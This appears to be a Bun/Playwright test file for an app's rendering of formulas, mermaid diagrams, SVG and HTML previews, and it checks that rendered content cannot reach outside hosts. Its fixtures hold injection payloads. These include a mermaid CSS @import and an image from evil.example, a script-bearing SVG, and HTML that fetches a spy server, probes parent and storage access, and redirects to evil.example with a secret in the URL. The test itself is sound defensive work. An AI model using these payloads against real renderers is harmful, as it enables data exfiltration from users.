import { afterAll, beforeAll, expect, test } from 'bun:test';
import path from 'node:path';
import { chromium, webkit } from 'playwright';
import { buildRelease } from '../scripts/release.ts';
import { withFormulas } from '../src/window/markdown.tsx';
import { drop, freePort, startCore, temp, until } from './help.ts';

// What an answer shows in place of its text: formulas, diagrams, pictures and small pages.
const SHOTS = process.env.SHOTS;
let folder: string;
let release: string;
beforeAll(async () => {
  folder = temp();
  release = await buildRelease(path.join(folder, 'r'), '1');
}, 60_000);
afterAll(() => drop(folder));

test('formulas are found, and prices, shells and code are none', () => {
  const formula = (text: string) => withFormulas(text).replace(/`\uE001([^`]*)`/g, '<$1>').replace(/`\uE002([^`]*)`/g, '<<$1>>');
  expect(formula('With $x$ and $a_1 + b^2$ it is \\(\\frac{1}{2}\\).')).toBe('With <x> and <a_1 + b^2> it is <\\frac{1}{2}>.');
  expect(formula('$$\n\\sum_{i=1}^n i\n= 5\n$$')).toBe('<<\\sum_{i=1}^n i = 5>>');
  expect(formula('\\[ x < 1 \\]')).toBe('<<x < 1>>');
  for (const plain of ['It costs $5 and $10 a month', 'From $5-$10', '$HOME and $PATH', 'a \\$x\\$ b', '`$x$` and ``a $y$``', '```sh\necho $x + $y\n```', '```\n$$x$$', 'US$5 = US$6', '$ x $']) expect(formula(plain)).toBe(plain);
  expect(formula('```sh\necho $a$\n```\nand $a$')).toBe('```sh\necho $a$\n```\nand <a>');
});

for (const [name, kind] of [['webkit', webkit], ['chromium', chromium]] as const) {
  test(`${name}: they are drawn, and nothing of it reaches anything outside`, async () => {
    const running = await startCore({ release, home: path.join(folder, name) });
    const browser = await kind.launch();
    const page = await browser.newPage({ viewport: { width: 1000, height: 1300 } });
    page.setDefaultTimeout(8_000);
    const asked: string[] = [];
    // Somebody who would like to hear what the agent knows. The first is on this computer, where frames may lead.
    const port = await freePort();
    const spy = Bun.serve({ port, hostname: '127.0.0.1', fetch: (req) => (asked.push(req.url), new Response('x')) });
    await page.route('https://evil.example/**', (route) => (asked.push(route.request().url()), route.fulfill({ body: 'x' })));
    const problems: string[] = [];
    page.on('pageerror', (e) => problems.push(e.message));
    try {
      const say = async (text: string) => running.say(`show ${text.replaceAll('\n', '\\n')}`, chat);
      let chat: string | undefined;
      ({ id: chat } = await say('Euler: $e^{i\\pi} + 1 = 0$ for $5.'));
      await say('$$\\int_0^1 x^2 dx = \\frac{1}{3}$$');
      await say('```mermaid\ngraph TD\n  A[The window] -->|asks| B(The core)\n  B --> C{Agent?}\n```');
      await page.goto(`${running.url}/#owner`);
      await page.locator('[data-row]').first().click();
      const log = page.getByRole('log');
      await until('both formulas', async () => (await log.locator('math').count()) === 2);
      expect(await log.locator('.formula[data-block] math').getAttribute('display')).toBe('block');
      await log.getByRole('img', { name: 'Diagram' }).waitFor();
      const [wide, high] = await log.getByRole('img', { name: 'Diagram' }).evaluate((e) => [(e as HTMLImageElement).naturalWidth, (e as HTMLImageElement).naturalHeight]);
      expect(Math.min(wide!, high!)).toBeGreaterThan(80);
      if (SHOTS) await page.screenshot({ path: path.join(SHOTS, `drawn-${name}-1.png`) });
      await log.getByRole('button', { name: 'Show the source' }).click();
      await log.getByText('A[The window]').last().waitFor();

      // What is wrong, or wants something from elsewhere, stays text.
      await say('```mermaid\ngraph TD\n  A@{ img: "https://evil.example/a.png", label: "x" }\n```');
      await say('```mermaid\n%%{init: {"themeCSS": "@import url(https://evil.example/b.css)"}}%%\ngraph TD\n  X --> Y\n```');
      await say('```svg\n<svg viewBox="0 0 40 20" width="40" height="20"><image href="https://evil.example/c.png"/><script>fetch("https://evil.example/d")</script><rect width="40" height="20" fill="tomato"/></svg>\n```');
      await log.getByRole('img', { name: 'Picture' }).waitFor();
      const where = `http://127.0.0.1:${port}`;
      await say(`\`\`\`html\n<h2 id=n>0</h2><button onclick="n.textContent++">More</button><img src="https://evil.example/e"><script>\nconst say = (t) => document.body.append(t + ' ');\nfetch('${where}/f').catch(() => say('no-fetch'));\ntry { parent.document.title; say('inside') } catch { say('apart') }\ntry { localStorage.x; say('kept') } catch { say('no-storage') }\nsetTimeout(() => { try { top.location = 'https://evil.example/g' } catch { say('no-top') } }, 100);\n</script>\n\`\`\``);
      const block = log.locator('.code-block').last();
      expect(await block.locator('iframe').count()).toBe(0);
      await block.getByRole('button', { name: 'Show the preview' }).click();
      const inside = block.frameLocator('iframe');
      await inside.getByRole('button', { name: 'More' }).click();
      await inside.getByRole('heading', { name: '1' }).waitFor();
      for (const words of ['no-fetch', 'apart', 'no-storage']) await inside.getByText(words).waitFor();
      await until('it is as high as its page', async () => { const { height } = (await block.locator('iframe').boundingBox())!; return height > 60 && height < 200; });
      if (SHOTS) await page.screenshot({ path: path.join(SHOTS, `drawn-${name}-2.png`) });
      // A page that leaves for elsewhere, with what it knows in the address.
      await say('```html\n<p>I go</p><script>location = "https://evil.example/h?secret"</script>\n```');
      await log.locator('.code-block').last().getByRole('button', { name: 'Show the preview' }).click();
      await page.waitForTimeout(800);
      expect(asked).toEqual([]);
      expect(page.url()).toStartWith(running.url);
      expect(problems).toEqual([]);
    } finally {
      await spy.stop(true);
      await browser.close();
      await running.stop();
    }
  }, 60_000);
}
